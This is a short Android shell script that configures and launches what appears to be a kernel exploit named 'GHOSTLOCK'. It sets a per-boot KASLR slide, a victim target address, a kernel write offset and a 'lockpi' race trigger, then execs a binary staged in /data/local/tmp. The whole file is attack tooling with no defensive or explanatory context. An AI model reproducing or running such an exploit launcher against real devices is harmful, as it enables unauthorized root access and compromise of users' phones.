#!/system/bin/sh
export GHOSTLOCK_SLIDE=0x0  # rewritten for every boot by redo_chain.sh
export GHOSTLOCK_NO_PAGE=1
export GHOSTLOCK_EX1_SELF=1
export GHOSTLOCK_EX2=ex1task:+0x10
export GHOSTLOCK_TARGET=0x0  # rewritten from np_hold_victim4 output by redo_chain.sh
export GHOSTLOCK_WRITE_VAL=off:0x2db2f38
export GHOSTLOCK_PLAINVA=1
export GHOSTLOCK_WCHAN_GATE=1
export GHOSTLOCK_ROUTE_ATTEMPTS=1
export GHOSTLOCK_ROUTE_WAIT_SECONDS=2
export GHOSTLOCK_TRIGGER=lockpi
export GHOSTLOCK_TRIGGER_TIMEOUT_MS=30
export GHOSTLOCK_LOCKPI_OWNER_NICE=19
export GHOSTLOCK_EX3=12345
export GHOSTLOCK_HOLD=1
exec /data/local/tmp/gl2157r
